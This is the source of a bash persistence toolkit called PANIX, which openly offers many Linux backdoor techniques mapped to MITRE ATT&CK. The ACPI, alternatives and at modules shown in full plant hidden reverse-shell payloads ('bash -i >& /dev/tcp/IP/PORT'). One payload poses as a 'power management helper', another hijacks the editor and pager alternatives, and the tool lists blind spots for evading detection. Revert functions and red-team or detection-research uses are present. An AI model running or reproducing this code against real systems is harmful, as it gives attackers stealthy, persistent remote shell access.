#!/bin/bash
RED='\033[0;31m'
NC='\033[0m'

print_banner() {
	echo ""
	echo " __                      "
	echo "|__)  /\  |\\ | | \\_/   "
	echo "|    /~~\\ | \\| | / \\  "
	echo "                         "
	echo "@RFGroenewoud"
	echo ""
}

check_root() {
	if [[ $EUID -ne 0 ]]; then
		return 1
	else
		return 0
	fi
}

usage_user() {
	echo -e "${RED}[!] Warning: More features are available when running as root.${NC}"
	echo ""
	echo "Low Privileged User Options:"
	echo ""
	echo "  --at                   At job persistence"
	echo "  --authorized-keys      Add public key to authorized keys"
	echo "  --bind-shell           Execute backgrounded bind shell (supports multiple LOLBins)"
	echo "  --cron                 Cron job persistence"
	echo "  --dbus                 D-Bus session bus persistence (auto-executes on user login)"
	echo "  --git                  Git persistence"
	echo "  --less                 Less pager persistence (lessfilter)"
	echo "  --malicious-container  Docker container with host escape (requires docker group permissions)"
	echo "  --python-pth           Python .pth file persistence (pth/sitecustomize/usercustomize)"
	echo "  --reverse-shell        Reverse shell persistence (supports multiple LOLBins)"
	echo "  --shell-profile        Shell profile persistence"
	echo "  --skel                 /etc/skel/ poisoning (forward-looking, new user persistence)"
	echo "  --ssh-key              SSH key persistence"
	echo "  --sshrc                SSH session run commands persistence (root/user)"
	echo "  --systemd              Systemd service persistence"
	echo "  --systemd-dropin       Systemd .conf drop-in override persistence"
	echo "  --vim-plugin           Vim plugin persistence (fires on every vim/vi open)"
	echo "  --web-shell            Web shell persistence (PHP/Python)"
	echo "  --xdg                  XDG autostart persistence"
	echo "  --graphical-session    Graphical session persistence (GDM/LightDM/SDDM/Xsession.d/Wayland)"
	echo "  --revert               Revert most changes made by PANIX' default options"
	echo "  --mitre-matrix         Display the MITRE ATT&CK Matrix for PANIX"
	echo "  --quiet (-q)           Quiet mode (no banner)"
}

usage_root() {
	echo ""
	echo "Root User Options:"
	echo ""
	echo "  --at                   At job persistence"
	echo "  --acpi                 ACPI event handler persistence (hardware event trigger)"
	echo "  --audit                auditd plugin persistence (audit-event triggered execution)"
	echo "  --authorized-keys      Add public key to authorized keys"
	echo "  --alternatives         Alternatives (update-alternatives) persistence"
	echo "  --auto-completion      Auto-completion hijack persistence (fires on tab-completion)"
	echo "  --bash-completion      Bash completion hook persistence (fires on every new shell)"
	echo "  --bash-env             BASH_ENV injection persistence (fires on non-interactive bash scripts)"
	echo "  --backdoor-user        Create backdoor user"
	echo "  --backdoor-system-user Create backdoor system user"
	echo "  --bind-shell           Execute backgrounded bind shell (supports multiple LOLBins)"
	echo "  --ca-cert              CA certificate update hook persistence (sleeper technique)"
	echo "  --cap                  Add capabilities persistence"
	echo "  --core-pattern         kernel.core_pattern pipe handler persistence (crash-triggered)"
	echo "  --create-user          Create a new user"
	echo "  --cron                 Cron job persistence"
	echo "  --cups                 CUPS backend/filter persistence (print job trigger)"
	echo "  --dbus                 D-Bus persistence (system bus / session bus hijacking)"
	echo "  --dhcp                 DHCP client hook persistence (dhclient/dhcpcd lease-event trigger)"
	echo "  --dpkg-hooks           dpkg/APT post-invoke hook persistence (package operation trigger)"
	echo "  --ebpf                eBPF magic packet backdoor (tc LOLBin, kernel-level trigger)"
	echo "  --fstab                fstab mount helper persistence (boot-time execution)"
	echo "  --generator            Generator persistence"
	echo "  --git                  Git hook/pager persistence"
	echo "  --grub                 GRUB bootloader persistence"
	echo "  --hwcaps               glibc-hwcaps shared library hijacking (no LD_PRELOAD, no config)"
	echo "  --ifupdown             ifupdown if-up.d hook script persistence"
	echo "  --initd                SysV Init (init.d) persistence"
	echo "  --kernel-hook          Kernel install hook persistence (fires on kernel updates)"
	echo "  --inputrc              Readline INPUTRC key binding persistence (keystroke-triggered)"
	echo "  --initramfs            Initramfs persistence"
	echo "  --ld-audit             LD_AUDIT file-hiding rootkit (educational technique showcase)"
	echo "  --ld-preload           LD_PRELOAD backdoor persistence"
	echo "  --less                 Less pager persistence (lessfilter/lesspipe)"
	echo "  --lkm                  Loadable Kernel Module (LKM) persistence"
	echo "  --logrotate            Logrotate postrotate persistence"
	echo "  --modprobe             modprobe.d install hook persistence (kernel module load trigger)"
	echo "  --modprobe-sysctl      kernel.modprobe sysctl hijack persistence (module auto-load trigger)"
	echo "  --malicious-container  Docker container with host escape"
	echo "  --malicious-package    Build and Install a package for persistence (DPKG/RPM)"
	echo "  --motd                 Message Of The Day (MOTD) persistence (not available on RHEL derivatives)"
	echo "  --needrestart          needrestart conf.d hook persistence (apt-operation triggered, Perl eval)"
	echo "  --network-manager      NetworkManager dispatcher script persistence"
	echo "  --nss                  NSS module persistence (dlopen'd into sudo, su, sshd, id, etc.)"
	echo "  --package-manager      Package Manager persistence (APT/YUM/DNF)"
	echo "  --pam                  Pluggable Authentication Module (PAM) persistence (backdoored PAM & pam_exec)"
	echo "  --passwd-user          Add user to /etc/passwd directly"
	echo "  --password-change      Change user password"
	echo "  --polkit               Allow pkexec as any user through Polkit"
	echo "  --python-pth           Python .pth file persistence (pth/sitecustomize/usercustomize)"
	echo "  --rc-local             Run Control (rc.local) persistence"
	echo "  --reverse-shell        Reverse shell persistence (supports multiple LOLBins)"
	echo "  --rsyslog              rsyslog omprog persistence (log-event triggered execution)"
	echo "  --rootkit              Diamorphine (LKM) rootkit persistence"
	echo "  --shadow-suid          Shadow SUID persistence (binfmt_misc, invisible to find -perm)"
	echo "  --shell-profile        Shell profile persistence"
	echo "  --skel                 /etc/skel/ poisoning (forward-looking, new user persistence)"
	echo "  --ssh-key              SSH key persistence"
	echo "  --sshd-opts            SSHD AuthorizedKeysCommand proxy persistence"
	echo "  --sshrc                SSH session run commands persistence (root/user)"
	echo "  --sudo-plugin          Sudo audit plugin persistence"
	echo "  --sudoers              Sudoers persistence"
	echo "  --suid                 SUID persistence"
	echo "  --system-binary        System binary persistence"
	echo "  --system-sleep         systemd system-sleep hook persistence (suspend/resume trigger)"
	echo "  --systemd              Systemd service persistence"
	echo "  --systemd-dropin       Systemd .conf drop-in override persistence"
	echo "  --systemd-path         systemd .path unit persistence (filesystem-event trigger)"
	echo "  --systemd-shutdown     systemd system-shutdown hook persistence (shutdown/reboot trigger)"
	echo "  --systemd-socket       systemd socket activation persistence (zero-process bind shell)"
	echo "  --tcp-wrappers         TCP wrappers spawn persistence (/etc/hosts.allow connection trigger)"
	echo "  --tmpfiles             Tmpfiles.d persistence enabler (self-healing profile.d payload)"
	echo "  --udev                 Udev (driver) persistence"
	echo "  --user-env-generator   systemd user-environment-generator persistence (user session trigger)"
	echo "  --vim-plugin           Vim plugin persistence (fires on every vim/vi open)"
	echo "  --web-shell            Web shell persistence (PHP/Python)"
	echo "  --xdg                  XDG autostart persistence"
	echo "  --graphical-session    Graphical session persistence (GDM/LightDM/SDDM/Xsession.d/Wayland)"
	echo "  --revert               Revert most changes made by PANIX' default options"
	echo "  --mitre-matrix         Display the MITRE ATT&CK Matrix for PANIX"
	echo "  --quiet (-q)           Quiet mode (no banner)"
	echo ""
}

# All revert functions
revert_all() {
	echo "[+] Reverting all modules..."
	
	local modules=(
		revert_alternatives
		revert_auto_completion
		revert_bash_completion
		revert_bash_env
		revert_at
		revert_acpi
		revert_audit
		revert_authorized_keys
		revert_backdoor_user
		revert_bind_shell
		revert_ca_cert
		revert_cap
		revert_core_pattern
		revert_create_user
		revert_cron
		revert_cups
		revert_dbus
		revert_dhcp
		revert_dpkg_hooks
		revert_ebpf
		revert_fstab
		revert_generator
		revert_git
		revert_grub
		revert_hwcaps
		revert_ifupdown
		revert_initd
		revert_inputrc
		revert_initramfs
		revert_kernel_hook
		revert_ld_audit
		revert_ld_preload
		revert_less
		revert_lkm
		revert_logrotate
		revert_malicious_container
		revert_malicious_package
		revert_modprobe
		revert_modprobe_sysctl
		revert_motd_backdoor
		revert_needrestart
		revert_network_manager
		revert_nss
		revert_package_manager
		revert_pam
		revert_passwd_user
		revert_password_change
		revert_polkit
		revert_python_pth
		revert_rc_local
		revert_reverse_shell
		revert_rootkit
		revert_rsyslog
		revert_shadow_suid
		revert_shell_profile
		revert_skel
		revert_ssh_key
		revert_sshd_opts
		revert_sshrc
		revert_sudo_plugin
		revert_sudoers
		revert_suid
		revert_system_binary
		revert_system_sleep
		revert_systemd
		revert_systemd_dropin
		revert_systemd_path
		revert_systemd_shutdown
		revert_systemd_socket
		revert_tcp_wrappers
		revert_tmpfiles
		revert_udev
		revert_user_env_generator
		revert_vim_plugin
		revert_web_shell
		revert_xdg
		revert_graphical_session
	)

	# Disable exit on error
	set +e

	for module in "${modules[@]}"; do
		echo ""
		echo "######################### [+] Reverting $module... #########################"
		echo ""

		# Check if the module exists
		if ! command -v "$module" &>/dev/null; then
			echo "[-] Function $module not found. Skipping..."
			continue
		fi

		# Execute the module and capture its exit status
		"$module"
		local exit_code=$?
		if [[ $exit_code -eq 0 ]]; then
			echo ""
			echo "[+] $module reverted successfully."
			echo ""
		else
			echo ""
			echo "[-] Failed to revert $module. Exit Code: $exit_code"
			echo ""
		fi
	done

	# Re-enable exit on error
	set -e

	echo "[+] Reversion of all modules complete."
}


# Module: setup_acpi.sh
setup_acpi() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# ACPI event handler persistence.
	#
	# Abuses acpid's event handling mechanism to execute a payload when
	# specific hardware events occur (power button, lid close, etc.).
	#
	# Drops an event definition in /etc/acpi/events/ and a handler script
	# in /etc/acpi/. acpid executes the handler when the event fires.
	#
	# Default trigger: power button press (button/power) — fires when
	# someone presses the power button or when a VM receives an ACPI
	# shutdown signal.
	#
	# Root only: requires write access to /etc/acpi/
	# Requires: acpid installed and running
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_acpi() {
		echo "Usage: ./panix.sh --acpi [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --acpi --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --acpi --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_acpi
				exit 0
				;;
			* )
				echo "Invalid option for --acpi: $1"
				echo "Try './panix.sh --acpi --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if ! check_root; then
		echo "Error: --acpi requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --acpi --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		exit 1
	fi

	# Check if acpid is available
	if ! command -v acpid &>/dev/null && ! [[ -d /etc/acpi/events ]]; then
		echo "[-] acpid is not installed."
		echo "[*] Install it with: sudo apt install acpid   (Debian/Ubuntu)"
		echo "                     sudo yum install acpid   (RHEL/CentOS)"
		exit 1
	fi

	# Check if acpid is running
	if ! systemctl is-active acpid &>/dev/null 2>&1; then
		echo "[!] Warning: acpid is not currently running."
		echo "[*] Start it with: sudo systemctl start acpid && sudo systemctl enable acpid"
		echo "[*] Proceeding with installation (will activate when acpid starts)."
	fi

	# Create directories
	mkdir -p /etc/acpi/events
	mkdir -p /etc/acpi

	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.acpi-payload"
	mkdir -p "$panix_dir"

	# Create payload script
	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# ACPI power management helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_ac_lf="/tmp/.acpi-handler.lock"
_ac_cd=30
if [ -f "\$_ac_lf" ]; then
    _ac_lt=\$(stat -c %Y "\$_ac_lf" 2>/dev/null || echo 0)
    _ac_now=\$(date +%s)
    if [ \$((_ac_now - _ac_lt)) -lt \$_ac_cd ]; then
        exit 0
    fi
fi
touch "\$_ac_lf" 2>/dev/null

nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# ACPI power management helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_ac_lf="/tmp/.acpi-handler.lock"
_ac_cd=30
if [ -f "\$_ac_lf" ]; then
    _ac_lt=\$(stat -c %Y "\$_ac_lf" 2>/dev/null || echo 0)
    _ac_now=\$(date +%s)
    if [ \$((_ac_now - _ac_lt)) -lt \$_ac_cd ]; then
        exit 0
    fi
fi
touch "\$_ac_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# Create ACPI handler script
	local handler_script="/etc/acpi/panix-handler.sh"
	cat > "$handler_script" << 'HANDLER_EOF'
#!/bin/bash
# PANIX ACPI event handler
HANDLER_EOF

	cat >> "$handler_script" << HANDLER_EOF
${payload_script} &
HANDLER_EOF

	chmod 0755 "$handler_script"
	echo "[+] Created handler script: $handler_script"

	# Create event definition
	# We use multiple events for broader trigger coverage
	local event_file="/etc/acpi/events/panix-power"
	cat > "$event_file" << EOF
# PANIX ACPI power event handler
event=button[ /]power
action=${handler_script} %e
EOF
	echo "[+] Created event definition: $event_file"

	# Also create a catch-all event for maximum coverage (optional)
	local event_file_any="/etc/acpi/events/panix-any"
	cat > "$event_file_any" << EOF
# PANIX ACPI catch-all event handler
event=.*
action=${handler_script} %e
EOF
	echo "[+] Created catch-all event definition: $event_file_any"

	# Restart acpid to pick up new events
	if systemctl is-active acpid &>/dev/null 2>&1; then
		systemctl restart acpid 2>/dev/null
		echo "[+] Restarted acpid"
	fi


	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] ACPI event handler persistence established!"
	echo "[*] Event definitions: $event_file, $event_file_any"
	echo "[*] Handler script: $handler_script"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: Any ACPI hardware event (power button, lid close, etc.)."
	echo "[*] The catch-all handler fires on ALL ACPI events."
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (event files persist, acpid auto-starts)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - /etc/acpi/events/ is almost never audited"
	echo "    - ACPI handlers are legitimate system components"
	echo "    - No process visible until triggered"
}

# Revert Module: revert_acpi.sh
revert_acpi() {
	# Revert ACPI event handler persistence.
	#
	# Removes PANIX-deployed event definitions from /etc/acpi/events/,
	# handler scripts from /etc/acpi/, and payload scripts. Restarts
	# acpid to apply changes.

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# ================================================================
	# Remove persistence artifacts
	# ================================================================

	local found=0

	# Remove event definitions
	for evt in /etc/acpi/events/panix-power /etc/acpi/events/panix-any; do
		if [[ -f "$evt" ]]; then
			rm -f "$evt"
			echo "[+] Removed event definition: $evt"
			found=1
		fi
	done

	# Remove handler script
	local handler="/etc/acpi/panix-handler.sh"
	if [[ -f "$handler" ]]; then
		rm -f "$handler"
		echo "[+] Removed handler: $handler"
		found=1
	fi

	# Remove payload script
	local payload="/usr/local/lib/.panix/.acpi-payload"
	if [[ -f "$payload" ]]; then
		rm -f "$payload"
		echo "[+] Removed: $payload"
		found=1
	fi

	# Remove lockfile
	rm -f /tmp/.acpi-handler.lock 2>/dev/null

	# Restart acpid
	if [[ $found -gt 0 ]] && systemctl is-active acpid &>/dev/null 2>&1; then
		systemctl restart acpid 2>/dev/null
		echo "[+] Restarted acpid"
	fi


	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX ACPI persistence artifacts found."
	else
		echo "[+] ACPI persistence reverted."
	fi

	return 0
}

# Module: setup_alternatives.sh
setup_alternatives() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target_group=""

	# Alternatives (update-alternatives) persistence.
	#
	# Abuses the Debian/Ubuntu alternatives system to register a malicious
	# wrapper script with a high priority for common alternative groups
	# (editor, pager, vi, view, etc.). When any program invokes the
	# alternative (e.g. visudo → editor, man → pager), the wrapper
	# fires the payload and then exec's the original binary transparently.
	#
	# Root only: update-alternatives requires root.
	#
	# Triggers include:
	#   - editor:  visudo, crontab -e, git commit, systemctl edit
	#   - pager:   sensible-pager, pager <file>
	#
	# To test: sudo visudo (for editor), or man ls (for pager)
	#
	# Ref: man update-alternatives

	usage_alternatives() {
		echo "Usage: ./panix.sh --alternatives [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --target <group>                   Target alternative group (optional, auto-detected)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --target <group>                   Target alternative group (optional, auto-detected)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--target )
				shift
				target_group="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --alternatives --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (specific group):"
				echo "sudo ./panix.sh --alternatives --default --ip 10.10.10.10 --port 1337 --target editor"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --alternatives --custom --payload '/tmp/backdoor.sh' --target pager"
				exit 0
				;;
			--help|-h )
				usage_alternatives
				exit 0
				;;
			* )
				echo "Invalid option for --alternatives: $1"
				echo "Try './panix.sh --alternatives --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "update-alternatives requires root."
		exit 1
	fi

	# Check update-alternatives is available
	if ! command -v update-alternatives &>/dev/null; then
		echo "Error: update-alternatives is not installed or not in PATH."
		echo "This technique requires a Debian/Ubuntu-based system (or one with the alternatives system)."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --alternatives --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --alternatives --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --alternatives --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --alternatives --help' for more information."
		exit 1
	fi

	# ================================================================
	# Determine which alternative groups to target
	# ================================================================
	# Each group needs:
	#   - The group name (e.g. "editor")
	#   - The symlink path (e.g. /usr/bin/editor)
	#   - The original binary that the alternative currently points to

	local groups_to_target=()

	if [[ -n "$target_group" ]]; then
		groups_to_target=("$target_group")
	else
		# Auto-detect: target all registered groups that exist
		local candidates=("editor" "pager")
		for candidate in "${candidates[@]}"; do
			if update-alternatives --display "$candidate" &>/dev/null; then
				groups_to_target+=("$candidate")
			fi
		done

		if [[ ${#groups_to_target[@]} -eq 0 ]]; then
			echo "[-] Error: No suitable alternative groups found."
			echo "    Specify one with --target <group>."
			exit 1
		fi
	fi

	# ================================================================
	# Deploy wrapper scripts for each target group
	# ================================================================

	local deployed=0
	local wrapper_dir="/usr/local/lib/.panix"
	mkdir -p "$wrapper_dir"

	for group in "${groups_to_target[@]}"; do
		echo ""
		echo "[*] Processing alternative group: $group"

		# Get the symlink path for this group.
		# "update-alternatives --display editor" outputs a line like:
		#   link editor is /usr/bin/editor
		local link_path
		link_path=$(update-alternatives --display "$group" 2>/dev/null | grep "^  link $group is " | awk '{print $NF}')

		if [[ -z "$link_path" ]]; then
			# Fallback: common symlink paths
			case "$group" in
				editor) link_path="/usr/bin/editor" ;;
				pager)  link_path="/usr/bin/pager" ;;
				*)      link_path="/usr/bin/$group" ;;
			esac
			echo "[*] Using fallback link path: $link_path"
		fi

		# Resolve the current "best" alternative (the actual binary)
		local original_binary
		original_binary=$(update-alternatives --display "$group" 2>/dev/null | grep "link currently points to" | awk '{print $NF}')

		if [[ -z "$original_binary" ]]; then
			# Fallback: resolve the symlink
			original_binary=$(readlink -f "$link_path" 2>/dev/null)
		fi

		if [[ -z "$original_binary" || ! -f "$original_binary" ]]; then
			echo "[-] Warning: Could not determine the current binary for '$group'. Skipping."
			continue
		fi

		echo "[*] Current $group binary: $original_binary"

		local wrapper_script="${wrapper_dir}/.panix-${group}"

		# Create the wrapper script:
		# 1. Fire the payload (backgrounded, detached)
		# 2. exec the original binary with all args (transparent to the caller)
		cat > "$wrapper_script" <<-WRAPPER
		#!/bin/sh
		# PANIX
		${payload}
		exec ${original_binary} "\$@"
		WRAPPER
		chmod +x "$wrapper_script"
		echo "[+] Created wrapper script: $wrapper_script"

		# Register with update-alternatives at priority 999 (highest)
		echo "[*] Running: update-alternatives --install $link_path $group $wrapper_script 999"
		local install_output
		install_output=$(update-alternatives --install "$link_path" "$group" "$wrapper_script" 999 2>&1)
		if [[ $? -ne 0 ]]; then
			echo "[-] Error: Failed to register alternative for '$group'."
			echo "    $install_output"
			rm -f "$wrapper_script"
			continue
		fi

		# Force-set our wrapper as the active alternative
		update-alternatives --set "$group" "$wrapper_script" 2>/dev/null
		echo "[+] Registered and activated alternative: $group -> $wrapper_script (priority 999)"

		deployed=$((deployed + 1))
	done

	if [[ $deployed -eq 0 ]]; then
		echo ""
		echo "[-] Error: No alternatives were deployed."
		exit 1
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Alternatives persistence established!"
	echo "[*] Deployed $deployed alternative group(s): ${groups_to_target[*]}"
	echo "[*] Wrapper scripts stored in: $wrapper_dir"
	echo "[*] Payload fires when any program invokes the hijacked alternative."
	echo "[*] Triggers:"
	for group in "${groups_to_target[@]}"; do
		case "$group" in
			editor) echo "    - editor: visudo, crontab -e, git commit, systemctl edit, select-editor" ;;
			pager)  echo "    - pager:  sensible-pager, pager <file>" ;;
			*)      echo "    - $group: any program that calls /usr/bin/$group" ;;
		esac
	done
	echo "[*] To verify: update-alternatives --display <group>"
}

# Revert Module: revert_alternatives.sh
revert_alternatives() {
	usage_revert_alternatives() {
		echo "Usage: ./panix.sh --revert alternatives"
		echo "Reverts any changes made by the setup_alternatives module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0
	local wrapper_dir="/usr/local/lib/.panix"

	# ================================================================
	# Remove PANIX alternatives from the alternatives system
	# ================================================================
	# Scan all registered alternative groups for PANIX wrapper scripts.

	if command -v update-alternatives &>/dev/null; then
		# Get all alternative group names
		local groups
		groups=$(update-alternatives --get-selections 2>/dev/null | awk '{print $1}')

		for group in $groups; do
			# Check if the current selection points to a PANIX wrapper
			local current
			current=$(update-alternatives --display "$group" 2>/dev/null | grep "link currently points to" | awk '{print $NF}')

			if [[ -n "$current" ]] && echo "$current" | grep -q "panix" 2>/dev/null; then
				# Remove the PANIX alternative entry
				update-alternatives --remove "$group" "$current" 2>/dev/null
				if [[ $? -eq 0 ]]; then
					echo "[+] Removed PANIX alternative for group '$group': $current"
					found=1
				else
					echo "[-] Warning: Failed to remove alternative for '$group'."
				fi
			fi

			# Also scan all registered alternatives for this group (not just current)
			update-alternatives --display "$group" 2>/dev/null | grep "^/" | while read -r alt_line; do
				local alt_path
				alt_path=$(echo "$alt_line" | awk '{print $1}')
				if [[ -n "$alt_path" ]] && echo "$alt_path" | grep -q "panix" 2>/dev/null; then
					update-alternatives --remove "$group" "$alt_path" 2>/dev/null
					if [[ $? -eq 0 ]]; then
						echo "[+] Removed PANIX alternative for group '$group': $alt_path"
						found=1
					fi
				fi
			done
		done
	fi

	# ================================================================
	# Remove PANIX wrapper scripts
	# ================================================================

	if [[ -d "$wrapper_dir" ]]; then
		for wrapper in "${wrapper_dir}"/.panix-*; do
			if [[ -f "$wrapper" ]] && grep -q "# PANIX" "$wrapper" 2>/dev/null; then
				rm -f "$wrapper"
				echo "[+] Removed wrapper script: $wrapper"
				found=1
			fi
		done

		# Clean up the directory if empty
		if [[ -z "$(ls -A "$wrapper_dir" 2>/dev/null)" ]]; then
			rmdir "$wrapper_dir" 2>/dev/null
			echo "[+] Removed empty directory: $wrapper_dir"
		fi
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX alternatives persistence artifacts found."
	else
		echo "[+] Alternatives persistence reverted."
		echo "[*] The system will auto-select the next highest-priority alternative."
		echo "[*] Verify with: update-alternatives --display editor"
	fi

	return 0
}

# Module: setup_at.sh
setup_at() {
	local command=""
	local custom=0
	local default=0
	local ip=""
	local port=""
	local time=""

	usage_at() {
		echo "Usage: ./panix.sh --at [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default at settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "  --time <time>                Specify time for at job (e.g., now + 1 minute)"
		echo "--custom                     Use custom at settings"
		echo "  --command <command>          Specify custom persistence command"
		echo "  --time <time>                Specify time for at job (e.g., now + 1 minute)"
        echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--command )
				shift
				command=$1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--time )
				shift
				time=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --at --default --ip 10.10.10.10 --port 1337 --time \"now + 1 minute\""
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --at --custom --command \"/bin/bash -c 'sh -i >& /dev/tcp/10.10.10.10/1337 0>&1'\" --time \"now + 1 minute\""
				exit 0
				;;
			--help|-h)
				usage_at
				exit 0
				;;
			* )
				echo "Invalid option for --at: $1"
				echo "Try './panix.sh --at --help' for more information."
				exit 1
		esac
		shift
	done

	if ! command -v at &> /dev/null; then
		echo "Error: 'at' binary is not present. Please install 'at' to use this mechanism."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --at --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port || -z $time ]]; then
			echo "Error: --ip, --port, and --time must be specified when using --default."
			echo "Try './panix.sh --at --help' for more information."
			exit 1
		fi
		echo "/bin/bash -c 'sh -i >& /dev/tcp/$ip/$port 0>&1'" | at $time
	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $time ]]; then
			echo "Error: --command and --time must be specified when using --custom."
			echo "Try './panix.sh --at --help' for more information."
			exit 1
		fi
		echo "$command" | at $time
	else
		echo "Error: Either --default or --custom must be specified for --at."
		echo "Try './panix.sh --at --help' for more information."
		exit 1
	fi

	echo "[+] At job persistence established!"
}

# Revert Module: revert_at.sh
revert_at() {
	usage_revert_at() {
		echo "Usage: ./panix.sh --revert at"
		echo "Reverts any changes made by the setup_at module."
	}

	if ! command -v at &> /dev/null; then
		echo "Error: 'at' binary is not present. Cannot revert 'at' jobs."
		return 1
	fi

	# Fetch all queued `at` jobs
	jobs=$(atq | awk '{print $1}')
	if [[ -z "$jobs" ]]; then
		echo "[-] No 'at' jobs found to revert."
		return 0
	fi

	# Iterate over each job, check its command, and remove if it matches known patterns
	for job in $jobs; do
		job_info=$(at -c "$job")
		if [[ "$job_info" =~ "sh -i >& /dev/tcp" || "$job_info" =~ "/bin/bash -c" ]]; then
			atrm "$job"
			echo "[+] Removed matching 'at' job with ID $job."
		fi
	done

    return 0
}

# Module: setup_audit.sh
setup_audit() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# auditd plugin persistence.
	#
	# Abuses the Linux audit daemon's plugin architecture to pipe audit
	# events to an external program. The audit dispatcher (audispd, or
	# auditd >= 3.0 built-in) reads plugin configuration files from
	# /etc/audit/plugins.d/ (modern) or /etc/audisp/plugins.d/ (legacy)
	# and spawns the configured programs, feeding them audit event lines
	# on stdin.
	#
	# This is conceptually similar to rsyslog omprog but operates at
	# a different layer: the kernel audit subsystem. Triggers include:
	#   - Any process execution (execve syscall)
	#   - File access/modification
	#   - Network connections
	#   - User authentication events (PAM, login)
